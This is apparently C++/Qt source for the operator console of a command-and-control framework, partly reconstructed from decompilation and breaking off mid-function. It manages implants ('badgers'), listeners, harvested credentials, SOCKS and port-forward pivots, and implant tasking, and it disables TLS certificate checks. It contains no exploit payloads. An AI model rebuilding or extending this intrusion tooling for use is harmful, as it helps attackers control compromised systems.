// ControlCentrev2 - reconstructed from commander binary symbols and decompilation.
// The generated header only exposes Ui::ControlCentrev2 *ui, so the original
// constructor arguments and cross-call state are carried in dynamic properties
// (documented in NOTES / the report): _ws, _secure_ws, _address, _user, _token,
// _badgers, _bind_ips, _profiles, _column_info, _last_saved_directory, _docks,
// _mutex, _help_map, _help_map_min, _help_map_net, _timer_map, _downloads_widget.
#include "ControlCentrev2.h"
#include "ui/ui_ControlCentrev2.h"

#include <QAbstractItemView>
#include <QAction>
#include <QApplication>
#include <QClipboard>
#include <QColorDialog>
#include <QDateTime>
#include <QDir>
#include <QDockWidget>
#include <QFile>
#include <QFileDialog>
#include <QFileInfo>
#include <QHeaderView>
#include <QIcon>
#include <QItemSelectionModel>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QJsonValue>
#include <QKeySequence>
#include <QLineEdit>
#include <QMap>
#include <QMenu>
#include <QMutex>
#include <QMutexLocker>
#include <QPlainTextEdit>
#include <QPushButton>
#include <QScrollArea>
#include <QShortcut>
#include <QSignalMapper>
#include <QTabBar>
#include <QTableWidget>
#include <QTextCursor>
#include <QTextDocument>
#include <QTextEdit>
#include <QTextStream>
#include <QThread>
#include <QTimer>
#include <QToolButton>
#include <QTreeWidget>
#include <QTreeWidgetItem>
#include <QUrl>
#include <QVariant>
#include <QWebSocket>
#include <QWidget>

#include "apistub/all.h"
#include "AddClickScript.h"
#include "AddCreds.h"
#include "AddDOHListener.h"
#include "AddListener.h"
#include "AddNewUser.h"
#include "AddPayloadProfile.h"
#include "AutorunViewer.h"
#include "BadgerDataExporter.h"
#include "BadgerDeleteConfirmatinon.h"
#include "BadgerTerminal.h"
#include "BruteAbout.h"
#include "BulkQuery.h"
#include "CommanderSettings.h"
#include "CredToMakeToken.h"
#include "DelUser.h"
#include "DownloadProgress.h"
#include "DownloadedFiles.h"
#include "EditDohListener.h"
#include "EditHttpListener.h"
#include "GetFileName.h"
#include "HostFile.h"
#include "ItemDelegatePaint.h"
#include "KickUser.h"
#include "KillSwitch.h"
#include "LoadClickScript.h"
#include "LoadLDAPSentinel.h"
#include "LsFileExplorer.h"
#include "MessageInfoSelectionWindow.h"
#include "MessageInfoWindow.h"
#include "PayloadProfiler.h"
#include "PayloadServiceInfo.h"
#include "ProcessManager.h"
#include "RatelWorkerThread.h"
#include "RootPageChanger.h"
#include "RportForwardManager.h"
#include "SelectDnsBadgerType.h"
#include "SetBdgrCreds.h"
#include "ShowHostedFiles.h"
#include "SocksManager.h"
#include "Stager.h"
#include "StopListener.h"
#include "SwitchProfile.h"
#include "TcpPivotViewer.h"
#include "UserActivity.h"
#include "WebHooks.h"

namespace {

QWebSocket *ccWs(QObject *o) {
    if (!o)
        return nullptr;
    return qobject_cast<QWebSocket *>(o->property("_ws").value<QObject *>());
}

QWebSocket *ccSecureWs(QObject *o) {
    if (!o)
        return nullptr;
    return qobject_cast<QWebSocket *>(o->property("_secure_ws").value<QObject *>());
}

void ccSend(QObject *self, const QJsonObject &obj) {
    if (QWebSocket *ws = ccWs(self))
        ws->sendTextMessage(QString::fromUtf8(QJsonDocument(obj).toJson(QJsonDocument::Indented)));
}

void ccSendSecure(QObject *self, const QJsonObject &obj) {
    if (QWebSocket *ws = ccSecureWs(self))
        ws->sendTextMessage(QString::fromUtf8(QJsonDocument(obj).toJson(QJsonDocument::Indented)));
}

QString ccCell(QTableWidget *table, int row, int col) {
    if (!table)
        return QString();
    QTableWidgetItem *item = table->item(row, col);
    return item ? item->text() : QString();
}

QList<int> ccSelectedRows(QTableWidget *table) {
    QList<int> rows;
    if (!table || !table->selectionModel())
        return rows;
    const QModelIndexList indexes = table->selectionModel()->selectedRows();
    for (const QModelIndex &idx : indexes)
        rows.append(idx.row());
    return rows;
}

QStringList ccBadgerIds(QTableWidget *table, const QList<int> &rows) {
    QStringList ids;
    for (int row : rows) {
        const QString id = ccCell(table, row, 4);
        if (!id.isEmpty())
            ids.append(id);
    }
    return ids;
}

template <typename T>
T *ccPtrProp(QObject *o, const char *name) {
    return static_cast<T *>(o->property(name).value<void *>());
}

QMap<QString, BadgerHelpManager> *ccHelpMap(QObject *o, const char *name = "_help_map") {
    QMap<QString, BadgerHelpManager> *m = ccPtrProp<QMap<QString, BadgerHelpManager> >(o, name);
    if (!m) {
        m = new QMap<QString, BadgerHelpManager>();
        o->setProperty(name, QVariant::fromValue<void *>(m));
    }
    return m;
}

QMap<QString, QDockWidget *> *ccDocks(QObject *o) {
    QMap<QString, QDockWidget *> *m = ccPtrProp<QMap<QString, QDockWidget *> >(o, "_docks");
    if (!m) {
        m = new QMap<QString, QDockWidget *>();
        o->setProperty("_docks", QVariant::fromValue<void *>(m));
    }
    return m;
}

QMutex *ccMutex(QObject *o) {
    QMutex *m = ccPtrProp<QMutex>(o, "_mutex");
    if (!m) {
        m = new QMutex();
        o->setProperty("_mutex", QVariant::fromValue<void *>(m));
    }
    return m;
}

QMap<QString, QTimer *> *ccTimerMap(QObject *o) {
    QMap<QString, QTimer *> *m = ccPtrProp<QMap<QString, QTimer *> >(o, "_timer_map");
    if (!m) {
        m = new QMap<QString, QTimer *>();
        o->setProperty("_timer_map", QVariant::fromValue<void *>(m));
    }
    return m;
}

QString ccLastDir(QObject *o) {
    return o->property("_last_saved_directory").toString();
}

void ccSetLastDir(QObject *o, const QString &dir) {
    o->setProperty("_last_saved_directory", dir);
}

void ccUpdateLastDirFromPath(QObject *o, const QString &path) {
    if (!path.isEmpty())
        ccSetLastDir(o, QFileInfo(path).path());
}

void ccShowMessage(QWidget *parent, const QString &title, const QString &message) {
    MessageInfoWindow *w = new MessageInfoWindow(message, title, parent);
    w->setAttribute(Qt::WA_DeleteOnClose);
    w->show();
}

void ccShowCopyMessage(QWidget *parent, const QString &title, const QString &message,
                       const QString &detail) {
    MessageInfoSelectionWindow *w =
        new MessageInfoSelectionWindow(message, detail, title, parent);
    w->setAttribute(Qt::WA_DeleteOnClose);
    w->show();
}

QWidget *ccMakeCloseButton(QTabWidget *tabs, QWidget *page, QObject *ctx, const char *slot) {
    Q_UNUSED(ctx);
    QTabBar *bar = tabs->tabBar();
    QPushButton *btn = new QPushButton(page);
    btn->setIcon(QIcon(QString::fromUtf8(":/icons/close.png")));
    btn->setFixedSize(20, 20);
    const int idx = tabs->indexOf(page);
    if (idx >= 0)
        bar->setTabButton(idx, QTabBar::RightSide, btn);
    QSignalMapper *mapper = new QSignalMapper(page);
    QObject::connect(btn, &QPushButton::clicked, mapper, [mapper]() { mapper->map(); });
    mapper->setMapping(btn, page);
    if (QString::fromLatin1(slot) == QString::fromLatin1("hideWidgetbyIndex"))
        QObject::connect(mapper, SIGNAL(mapped(QWidget *)), ctx, SLOT(hideWidgetbyIndex(QWidget *)));
    else
        QObject::connect(mapper, SIGNAL(mapped(QWidget *)), ctx, SLOT(closeWidgetbyIndex(QWidget *)));
    return btn;
}

QString ccSourceUrl(QObject *o) {
    QString address = o->property("_address").toString();
    if (address.isEmpty())
        address = o->property("_url").toString();
    const QStringList parts = address.split(QString::fromUtf8("//"));
    const QString host = parts.size() > 1 ? parts.at(1)
                                          : (parts.isEmpty() ? QString() : parts.at(0));
    return QString::fromUtf8("wss://") + host;
}

QJsonObject ccCredsObject(QObject *o) {
    QJsonObject creds;
    creds.insert(QString::fromUtf8("user"), o->property("_user").toString());
    creds.insert(QString::fromUtf8("token"), o->property("_token").toString());
    return creds;
}

void ccBadgerCommand(QObject *self, const QString &badger, const QString &cmd) {
    QJsonObject bgr;
    bgr.insert(QString::fromUtf8("badger"), badger);
    bgr.insert(QString::fromUtf8("cmd"), cmd);
    QJsonObject obj;
    obj.insert(QString::fromUtf8("task"), 17);
    obj.insert(QString::fromUtf8("bgr_cmd"), bgr);
    ccSend(self, obj);
}

void ccRemoveBadgerTimers(QObject *self, QMap<QString, QTimer *> *map, const QString &key) {
    QTimer *t = map ? map->take(key) : nullptr;
    if (t) {
        t->stop();
        t->disconnect();
        t->deleteLater();
    }
    Q_UNUSED(self);
}

} // namespace

ControlCentrev2::ControlCentrev2(QWidget *parent) : QMainWindow(parent), ui(new Ui::ControlCentrev2) {
    ui->setupUi(this);

    // recovered partial: original ctor took (BruteVarManager&, QString tabName,
    // QWidget* parent).  The generated header has only QWidget*; all original
    // members are carried in dynamic properties and initialised here.
    setProperty("_address", QString());
    setProperty("_url", QString());
    setProperty("_user", QString());
    setProperty("_token", QString());
    setProperty("_tab_name", property("_tab_name").toString());
    setProperty("_version", QString::fromUtf8("1.2"));
    setProperty("_badgers", QJsonObject());
    setProperty("_bind_ips", QStringList());
    setProperty("_profiles", QJsonObject());
    setProperty("_payload_configs", QJsonObject());
    setProperty("_column_info", QJsonObject());
    setProperty("_last_saved_directory", QDir::currentPath());
    setProperty("_hide_dead_badgers", false);
    setProperty("_scratchpad_editable", false);
    setProperty("_mutex", QVariant::fromValue<void *>(new QMutex()));
    setProperty("_docks", QVariant::fromValue<void *>(new QMap<QString, QDockWidget *>()));
    setProperty("_timer_map", QVariant::fromValue<void *>(new QMap<QString, QTimer *>()));
    setProperty("_help_map", QVariant::fromValue<void *>(new QMap<QString, BadgerHelpManager>()));
    setProperty("_help_map_min", QVariant::fromValue<void *>(new QMap<QString, BadgerHelpManager>()));
    setProperty("_help_map_net", QVariant::fromValue<void *>(new QMap<QString, BadgerHelpManager>()));

    if (ui->tabWidget)
        ui->tabWidget->tabBar()->setDrawBase(false);
    if (ui->tabWidget_pads)
        ui->tabWidget_pads->tabBar()->setDrawBase(false);

    // Status bar stat labels (original this+14..+19).
    const QStringList lblProps = {
        QString::fromUtf8("_lbl_badger"), QString::fromUtf8("_lbl_pivot"),
        QString::fromUtf8("_lbl_privileged"), QString::fromUtf8("_lbl_workstations"),
        QString::fromUtf8("_lbl_operators"), QString::fromUtf8("_lbl_extips")
    };
    for (const QString &p : lblProps) {
        QLabel *lbl = new QLabel(this);
        lbl->setFrameShape(QFrame::NoFrame);
        if (ui->statusbar)
            ui->statusbar->addWidget(lbl);
        setProperty(p.toUtf8().constData(), QVariant::fromValue<QObject *>(lbl));
    }

    // Table setup from ctor decompilation.
    ui->tableWidget_listener->setRowCount(0);
    ui->tableWidget_listener->setColumnCount(7);
    ui->tableWidget_listener->setSelectionBehavior(QAbstractItemView::SelectRows);
    ui->tableWidget_listener->setContextMenuPolicy(Qt::CustomContextMenu);
    {
        QHeaderView *h = ui->tableWidget_listener->horizontalHeader();
        for (int i = 0; i < 7; ++i)
            h->setSectionResizeMode(i, QHeaderView::Stretch);
        h->setStretchLastSection(true);
    }
    connect(ui->tableWidget_listener, &QWidget::customContextMenuRequested,
            this, &ControlCentrev2::listenerContextMenu);

    ui->tableWidget_badger->setRowCount(0);
    ui->tableWidget_badger->setColumnCount(17);
    ui->tableWidget_badger->setSelectionBehavior(QAbstractItemView::SelectRows);
    ui->tableWidget_badger->setContextMenuPolicy(Qt::CustomContextMenu);
    {
        QHeaderView *h = ui->tableWidget_badger->horizontalHeader();
        for (int i = 0; i < 16; ++i)
            h->setSectionResizeMode(i, QHeaderView::ResizeToContents);
        h->setSectionResizeMode(16, QHeaderView::Stretch);
        h->setStretchLastSection(true);
    }
    connect(ui->tableWidget_badger, &QWidget::customContextMenuRequested,
            this, &ControlCentrev2::badgerContextMenu);

    ui->tableWidget_creds->setRowCount(0);
    ui->tableWidget_creds->setColumnCount(4);
    ui->tableWidget_creds->setSelectionBehavior(QAbstractItemView::SelectRows);
    ui->tableWidget_creds->horizontalHeader()->setSectionResizeMode(QHeaderView::Stretch);
    ui->tableWidget_creds->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(ui->tableWidget_creds, &QWidget::customContextMenuRequested,
            this, &ControlCentrev2::credentialContextMenu);

    ui->tableWidget_downloads->setColumnCount(2);
    ui->tableWidget_downloads->horizontalHeader()->setSectionResizeMode(0, QHeaderView::ResizeToContents);
    ui->tableWidget_downloads->horizontalHeader()->setSectionResizeMode(1, QHeaderView::Stretch);
    ui->tableWidget_downloads->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(ui->tableWidget_downloads, &QWidget::customContextMenuRequested,
            this, &ControlCentrev2::downloadsMenu);

    ui->tableWidget_act_users->setRowCount(0);
    ui->tableWidget_act_users->setColumnCount(2);
    ui->tableWidget_act_users->setSelectionBehavior(QAbstractItemView::SelectRows);
    ui->tableWidget_act_users->horizontalHeader()->setSectionResizeMode(QHeaderView::Stretch);
    ui->tableWidget_inact_users->setRowCount(0);
    ui->tableWidget_inact_users->setColumnCount(2);
    ui->tableWidget_inact_users->setSelectionBehavior(QAbstractItemView::SelectRows);
    ui->tableWidget_inact_users->horizontalHeader()->setSectionResizeMode(QHeaderView::Stretch);

    // Menus built in the original constructor.
    // Operator menu.
    QMenu *userMenu = new QMenu(this);
    QAction *aAddOp = userMenu->addAction(QString::fromUtf8("Add Operator"));
    aAddOp->setIcon(QIcon(QString::fromUtf8(":/icons/add_user.png")));
    connect(aAddOp, &QAction::triggered, this, &ControlCentrev2::adduser_clicked);
    QAction *aRemOp = userMenu->addAction(QString::fromUtf8("Remove Operator"));
    aRemOp->setIcon(QIcon(QString::fromUtf8(":/icons/remove_user.png")));
    connect(aRemOp, &QAction::triggered, this, &ControlCentrev2::deluser_clicked);
    QAction *aChPass = userMenu->addAction(QString::fromUtf8("Change Password"));
    aChPass->setIcon(QIcon(QString::fromUtf8(":/icons/reset_user.png")));
    connect(aChPass, &QAction::triggered, this, &ControlCentrev2::kickuser_clicked);
    ui->toolButton_user->setMenu(userMenu);
    ui->toolButton_user->setPopupMode(QToolButton::MenuButtonPopup);

    // Profile / Listener / Payload menu.
    QMenu *profMenu = new QMenu(this);
    QAction *aAddHttp = profMenu->addAction(QString::fromUtf8("Add HTTP Listener"));
    aAddHttp->setIcon(QIcon(QString::fromUtf8(":/icons/add_listener.png")));
    connect(aAddHttp, &QAction::triggered, this, &ControlCentrev2::addhttplistener_clicked);
    QAction *aAddDoh = profMenu->addAction(QString::fromUtf8("Add DOH/DNS Listener"));
    aAddDoh->setIcon(QIcon(QString::fromUtf8(":/icons/add_listener.png")));
    connect(aAddDoh, &QAction::triggered, this, &ControlCentrev2::adddohlistener_clicked);
    profMenu->addSeparator();
    QMenu *profilesMenu = profMenu->addMenu(QIcon(QString::fromUtf8(":/icons/payload.png")),
                                            QString::fromUtf8("Profiles"));
    QAction *aPayloadProf = profilesMenu->addAction(QString::fromUtf8("Payload Profiles"));
    aPayloadProf->setIcon(QIcon(QString::fromUtf8(":/icons/wrench.png")));
    connect(aPayloadProf, &QAction::triggered, this, &ControlCentrev2::view_payload_config_clicked);
    QAction *aUploadCmd = profilesMenu->addAction(QString::fromUtf8("Upload Command Profile"));
    aUploadCmd->setIcon(QIcon(QString::fromUtf8(":/icons/inventory.png")));
    connect(aUploadCmd, &QAction::triggered, this, &ControlCentrev2::upload_cmd_profile_clicked);
    QAction *aUploadAuto = profilesMenu->addAction(QString::fromUtf8("Upload Autorun Profile"));
    aUploadAuto->setIcon(QIcon(QString::fromUtf8(":/icons/autorun.png")));
    connect(aUploadAuto, &QAction::triggered, this, &ControlCentrev2::upload_autorun_profile_clicked);
    QAction *aUploadClick = profilesMenu->addAction(QString::fromUtf8("Upload ClickScript Profile"));
    aUploadClick->setIcon(QIcon(QString::fromUtf8(":/icons/clickscript.png")));
    connect(aUploadClick, &QAction::triggered, this, &ControlCentrev2::upload_clickscript_profile_clicked);
    QAction *aAutoruns = profMenu->addAction(QString::fromUtf8("Autoruns"));
    aAutoruns->setIcon(QIcon(QString::fromUtf8(":/icons/autorun.png")));
    connect(aAutoruns, &QAction::triggered, this, &ControlCentrev2::viewautoruns_clicked);
    QAction *aClickScripts = profMenu->addAction(QString::fromUtf8("ClickScripts"));
    aClickScripts->setIcon(QIcon(QString::fromUtf8(":/icons/clickscript.png")));
    connect(aClickScripts, &QAction::triggered, this, &ControlCentrev2::load_clickscript_clicked);
    profMenu->addSeparator();
    QAction *aHosted = profMenu->addAction(QString::fromUtf8("Hosted Files"));
    aHosted->setIcon(QIcon(QString::fromUtf8(":/icons/host_file.png")));
    connect(aHosted, &QAction::triggered, this, &ControlCentrev2::showhosted_clicked);
    QAction *aRootPage = profMenu->addAction(QString::fromUtf8("Change Root Page"));
    aRootPage->setIcon(QIcon(QString::fromUtf8(":/icons/html.png")));
    connect(aRootPage, &QAction::triggered, this, &ControlCentrev2::rootPageChanger_clicked);
    QAction *aPsExec = profMenu->addAction(QString::fromUtf8("PsExec Config"));
    aPsExec->setIcon(QIcon(QString::fromUtf8(":/icons/psexec_config.png")));
    connect(aPsExec, &QAction::triggered, this, &ControlCentrev2::change_psexec_config_clicked);
    QAction *aImportBadger = profMenu->addAction(QString::fromUtf8("Import Badger(s)"));
    aImportBadger->setIcon(QIcon(QString::fromUtf8(":/icons/plus.png")));
    connect(aImportBadger, &QAction::triggered, this, &ControlCentrev2::add_badger_token_clicked);
    profMenu->addSeparator();
    ui->toolButton_profile->setMenu(profMenu);
    ui->toolButton_profile->setPopupMode(QToolButton::MenuButtonPopup);

    // Server menu.
    QMenu *serverMenu = new QMenu(this);
    QMenu *networkMenu = serverMenu->addMenu(QIcon(QString::fromUtf8(":/icons/ethernet.png")),
                                             QString::fromUtf8("Network"));
    QAction *aSocks = networkMenu->addAction(QString::fromUtf8("Socks Proxy (4a/5)"));
    aSocks->setIcon(QIcon(QString::fromUtf8(":/icons/socks_pivot.png")));
    connect(aSocks, &QAction::triggered, this, &ControlCentrev2::get_socks_clicked);
    QAction *aRport = networkMenu->addAction(QString::fromUtf8("Reverse Port Forwards"));
    aRport->setIcon(QIcon(QString::fromUtf8(":/icons/socks_pivot.png")));
    connect(aRport, &QAction::triggered, this, &ControlCentrev2::get_rportfwd_clicked);
    QAction *aTcp = networkMenu->addAction(QString::fromUtf8("TCP Listeners"));
    aTcp->setIcon(QIcon(QString::fromUtf8(":/icons/comms.png")));
    connect(aTcp, &QAction::triggered, this, &ControlCentrev2::get_tcp_pivots_clicked);
    QMenu *credMenu = serverMenu->addMenu(QIcon(QString::fromUtf8(":/icons/credential.png")),
                                          QString::fromUtf8("Credentials"));
    QAction *aAddCreds = credMenu->addAction(QString::fromUtf8("Add Credentials"));
    aAddCreds->setIcon(QIcon(QString::fromUtf8(":/icons/add_command.png")));
    connect(aAddCreds, &QAction::triggered, this, &ControlCentrev2::add_creds_clicked);
    QAction *aSaveCreds = credMenu->addAction(QString::fromUtf8("Save Credentials"));
    aSaveCreds->setIcon(QIcon(QString::fromUtf8(":/icons/save.png")));
    connect(aSaveCreds, &QAction::triggered, this, &ControlCentrev2::save_creds_clicked);
    QMenu *logMenu = serverMenu->addMenu(QIcon(QString::fromUtf8(":/icons/dashboard.png")),
                                         QString::fromUtf8("Logging && Monitoring"));
    QAction *aUa = logMenu->addAction(QString::fromUtf8("Toggle Useragent Validation"));
    aUa->setIcon(QIcon(QString::fromUtf8(":/icons/enable.png")));
    connect(aUa, &QAction::triggered, this, &ControlCentrev2::useragentValidation_clicked);
    QAction *aDohLogs = logMenu->addAction(QString::fromUtf8("Toggle DOH/DNS Debug Logs"));
    aDohLogs->setIcon(QIcon(QString::fromUtf8(":/icons/enable.png")));
    connect(aDohLogs, &QAction::triggered, this, &ControlCentrev2::enableDohLogs_clicked);
    QAction *aViewLogs = logMenu->addAction(QString::fromUtf8("View Logs"));
    aViewLogs->setIcon(QIcon(QString::fromUtf8(":/icons/search.png")));
    connect(aViewLogs, &QAction::triggered, this, &ControlCentrev2::listlogs_clicked);
    logMenu->addSeparator();
    QAction *aOpAct = logMenu->addAction(QString::fromUtf8("Operator Activity"));
    aOpAct->setIcon(QIcon(QString::fromUtf8(":/icons/history.png")));
    connect(aOpAct, &QAction::triggered, this, &ControlCentrev2::useractivity_clicked);
    QAction *aMitreTeam = logMenu->addAction(QString::fromUtf8("Export MITRE Team Graph (html)"));
    aMitreTeam->setIcon(QIcon(QString::fromUtf8(":/icons/team.png")));
    connect(aMitreTeam, &QAction::triggered, this, &ControlCentrev2::mitremap_clicked);
    QAction *aMitreAct = logMenu->addAction(QString::fromUtf8("Export BRc4 MITRE Graph (html)"));
    aMitreAct->setIcon(QIcon(QString::fromUtf8(":/icons/mitre.png")));
    connect(aMitreAct, &QAction::triggered, this, &ControlCentrev2::mitretemactivity_clicked);
    serverMenu->addSeparator();
    ui->toolButton_server->setMenu(serverMenu);
    ui->toolButton_server->setPopupMode(QToolButton::MenuButtonPopup);

    // Commander menu.
    QMenu *commMenu = new QMenu(this);
    QAction *aSettings = commMenu->addAction(QString::fromUtf8("Settings"));
    aSettings->setIcon(QIcon(QString::fromUtf8(":/icons/settings.png")));
    connect(aSettings, &QAction::triggered, this, [this]() {
        CommanderSettings *dlg = new CommanderSettings(this);
        dlg->setProperty("_settings", property("_column_info"));
        dlg->setProperty("_badger_table", QVariant::fromValue<QObject *>(ui->tableWidget_badger));
        dlg->setProperty("_last_saved_directory", ccLastDir(this));
        dlg->setAttribute(Qt::WA_DeleteOnClose);
        dlg->show();
    });
    QAction *aDead = commMenu->addAction(QString::fromUtf8("Hide/Show Dead Badgers"));
    aDead->setIcon(QIcon(QString::fromUtf8(":/icons/hideeye.png")));
    connect(aDead, &QAction::triggered, this, [this]() {
        setProperty("_hide_dead_badgers", !property("_hide_dead_badgers").toBool());
        hideDeadBadgers();
    });
    QAction *aAbout = commMenu->addAction(QString::fromUtf8("About Commander"));
    aAbout->setIcon(QIcon(QString::fromUtf8(":/icons/question.png")));
    connect(aAbout, &QAction::triggered, this, [this]() {
        BruteAbout *dlg = new BruteAbout(property("_version").toString(), this);
        dlg->setAttribute(Qt::WA_DeleteOnClose);
        dlg->show();
    });
    ui->toolButton_commander->setMenu(commMenu);
    ui->toolButton_commander->setPopupMode(QToolButton::MenuButtonPopup);

    // Logs widget (original this+34): hidden DownloadedFiles page.
    DownloadedFiles *downloads = new DownloadedFiles(this);
    downloads->setProperty("_ws", property("_ws"));
    QJsonObject logObj;
    logObj.insert(QString::fromUtf8("logs"), QJsonValue(QJsonValue::Null));
    downloads->setProperty("_log_object", logObj);
    downloads->setProperty("_last_saved_directory", ccLastDir(this));
    downloads->hide();
    setProperty("_downloads_widget", QVariant::fromValue<QObject *>(downloads));

    // Background websocket URL worker thread (original RatelWorkerThread).
    RatelWorkerThread *worker = new RatelWorkerThread();
    connect(worker, &RatelWorkerThread::worker_request, this, &ControlCentrev2::startPrimaryWorker);
    worker->start();
    setProperty("_worker", QVariant::fromValue<QObject *>(worker));

    // Heartbeat timer.
    QTimer *beat = new QTimer(this);
    connect(beat, &QTimer::timeout, this, &ControlCentrev2::updateBeat);
    beat->start(2000);
    setProperty("_beat_timer", QVariant::fromValue<QObject *>(beat));

    enableShortCutKeys();

    // Load column visibility configuration.
    QFile conf(QString::fromUtf8("ratel.conf"));
    if (conf.open(QIODevice::ReadOnly)) {
        QTextStream in(&conf);
        const QJsonDocument doc = QJsonDocument::fromJson(in.readAll().toUtf8());
        QJsonObject root = doc.object();
        QJsonObject colInfo = root.value(QString::fromUtf8("columnInfo")).toObject();
        setProperty("_column_info", colInfo);
        configureBadgerColumns(colInfo);
        conf.close();
    }
}

ControlCentrev2::~ControlCentrev2() {
    // Clean up dynamic state allocated by this reconstruction.
    if (QMap<QString, QTimer *> *tm = ccPtrProp<QMap<QString, QTimer *> >(this, "_timer_map")) {
        for (auto it = tm->begin(); it != tm->end(); ++it) {
            if (QTimer *t = it.value()) {
                t->stop();
                t->deleteLater();
            }
        }
        delete tm;
    }
    delete ccPtrProp<QMutex>(this, "_mutex");
    delete ccPtrProp<QMap<QString, QDockWidget *> >(this, "_docks");
    delete ccPtrProp<QMap<QString, BadgerHelpManager> >(this, "_help_map");
    delete ccPtrProp<QMap<QString, BadgerHelpManager> >(this, "_help_map_min");
    delete ccPtrProp<QMap<QString, BadgerHelpManager> >(this, "_help_map_net");
    delete ui;
}

// ---------------------------------------------------------------------------
// Websocket / connection handling
// ---------------------------------------------------------------------------

void ControlCentrev2::sendWMessage(QJsonObject obj) {
    ccSend(this, obj);
}

void ControlCentrev2::onWSslErrors(QList<QSslError> const &) {
    if (QWebSocket *ws = ccWs(this))
        ws->ignoreSslErrors();
}

void ControlCentrev2::onSecureChannelSslErrors(QList<QSslError> const &) {
    if (QWebSocket *ws = ccSecureWs(this))
        ws->ignoreSslErrors();
}

void ControlCentrev2::onSecureMessageReceived(QString msg) {
    ui->plainTextEdit_chatoutput->moveCursor(QTextCursor::End);
    ui->plainTextEdit_chatoutput->insertPlainText(msg);
    ui->plainTextEdit_chatoutput->moveCursor(QTextCursor::End);
}

void ControlCentrev2::onSecureChannelConnected() {
    if (QWebSocket *ws = ccSecureWs(this)) {
        disconnect(ws, &QWebSocket::textMessageReceived, this, &ControlCentrev2::onSecureMessageReceived);
        connect(ws, &QWebSocket::textMessageReceived, this, &ControlCentrev2::onSecureMessageReceived);
    }
    QJsonObject obj;
    obj.insert(QString::fromUtf8("creds"), ccCredsObject(this));
    ccSendSecure(this, obj);
}

void ControlCentrev2::onSecureChannelDisconnected() {
    if (QWebSocket *ws = ccSecureWs(this))
        ws->close(QWebSocketProtocol::CloseCodeNormal, QString());
    ui->pushButton_schannel->setText(QString::fromUtf8("Open Secure Channel"));
    ui->lineEdit_chattext->setReadOnly(true);
}

void ControlCentrev2::onWConnected() {
    QWebSocket *ws = ccWs(this);
    if (ws) {
        disconnect(ws, &QWebSocket::textMessageReceived, this, &ControlCentrev2::onWSMessageReceived);
        connect(ws, &QWebSocket::textMessageReceived, this, &ControlCentrev2::onWSMessageReceived);
    }
    QJsonObject obj;
    obj.insert(QString::fromUtf8("creds"), ccCredsObject(this));
    obj.insert(QString::fromUtf8("task"), 0);
    sendWMessage(obj);
}

void ControlCentrev2::onWDisconnected() {
    QTabWidget *tabs = nullptr;
    if (QWidget *p = parentWidget())
        tabs = p->findChild<QTabWidget *>();
    if (!tabs)
        tabs = findChild<QTabWidget *>();
    if (tabs) {
        const QString tabName = property("_tab_name").toString();
        for (int i = 0; i < tabs->count(); ++i) {
            if (tabs->tabText(i) == tabName) {
                if (QTimer *t = qobject_cast<QTimer *>(property("_beat_timer").value<QObject *>()))
                    t->stop();
                tabs->setTabText(i, tabName + QString::fromUtf8(" (x_x)"));
                break;
            }
        }
    }
    ui->label_status->setStyleSheet(QString::fromUtf8("color: red;"));
    ui->label_status->setText(QString::fromUtf8(" (X_X)"));
    ui->tabWidget->setDisabled(true);
    ui->tabWidget_pads->setDisabled(true);
}

void ControlCentrev2::startPrimaryWorker() {
    QWebSocket *ws = ccWs(this);
    if (!ws) {
        ws = new QWebSocket(QString(), QWebSocketProtocol::VersionLatest, this);
        setProperty("_ws", QVariant::fromValue<QObject *>(ws));
    }
    const QUrl url(ccSourceUrl(this));
    disconnect(ws, &QWebSocket::connected, this, &ControlCentrev2::onWConnected);
    disconnect(ws, &QWebSocket::disconnected, this, &ControlCentrev2::onWDisconnected);
    disconnect(ws, QOverload<const QList<QSslError> &>::of(&QWebSocket::sslErrors),
               this, &ControlCentrev2::onWSslErrors);
    connect(ws, &QWebSocket::connected, this, &ControlCentrev2::onWConnected);
    connect(ws, QOverload<const QList<QSslError> &>::of(&QWebSocket::sslErrors),
            this, &ControlCentrev2::onWSslErrors);
    connect(ws, &QWebSocket::disconnected, this, &ControlCentrev2::onWDisconnected);
    ws->open(url);
}

void ControlCentrev2::on_pushButton_schannel_clicked() {
    if (ui->pushButton_schannel->isChecked()) {
        QWebSocket *ws = new QWebSocket(QString(), QWebSocketProtocol::VersionLatest, nullptr);
        setProperty("_secure_ws", QVariant::fromValue<QObject *>(ws));
        const QUrl url(ccSourceUrl(this) + QString::fromUtf8("/br_securechat"));
        connect(ws, &QWebSocket::connected, this, &ControlCentrev2::onSecureChannelConnected);
        connect(ws, QOverload<const QList<QSslError> &>::of(&QWebSocket::sslErrors),
                this, &ControlCentrev2::onSecureChannelSslErrors);
        connect(ws, &QWebSocket::disconnected, this, &ControlCentrev2::onSecureChannelDisconnected);
        ws->open(url);
        ui->pushButton_schannel->setText(QString::fromUtf8("Disconnect"));
        ui->lineEdit_chattext->setReadOnly(false);
    } else {
        if (QWebSocket *ws = ccSecureWs(this))
            ws->close(QWebSocketProtocol::CloseCodeNormal, QString());
        ui->pushButton_schannel->setText(QString::fromUtf8("Open Secure Channel"));
        ui->lineEdit_chattext->setReadOnly(true);
    }
}

void ControlCentrev2::on_lineEdit_chattext_returnPressed() {
    const QString text = ui->lineEdit_chattext->text() + QString::fromUtf8("\n");
    if (QWebSocket *ws = ccSecureWs(this))
        ws->sendTextMessage(text);
    ui->lineEdit_chattext->clear();
}

void ControlCentrev2::onWSMessageReceived(QString msg) {
    ui->label_status->setText(QString::fromUtf8("(o_o)"));
    const QJsonDocument doc = QJsonDocument::fromJson(msg.toUtf8());
    if (!doc.isNull())
        serverConfigurationParser(doc.object());
}

void ControlCentrev2::showCustomMessage(QString title, QString message) {
    ccShowMessage(this, title, message);
}

void ControlCentrev2::showCustomCopyMessage(QString title, QString message, QString detail) {
    ccShowCopyMessage(this, title, message, detail);
}

void ControlCentrev2::updateBeat() {
    // recovered partial: original heartbeat text literal was not recovered as a
    // named symbol; keep a simple status indicator and toggle.
    const bool on = property("_beat_toggle").toBool();
    setProperty("_beat_toggle", !on);
    ui->label_status->setText(on ? QString::fromUtf8("o") : QString::fromUtf8("O"));
}

// ---------------------------------------------------------------------------
// Parsers / table population
// ---------------------------------------------------------------------------

void ControlCentrev2::credParser(QJsonArray arr) {
    ui->tableWidget_creds->setSortingEnabled(false);
    const int n = arr.size();
    ui->tableWidget_creds->setRowCount(n);
    for (int i = 0; i < n; ++i) {
        const QJsonObject o = arr.at(i).toObject();
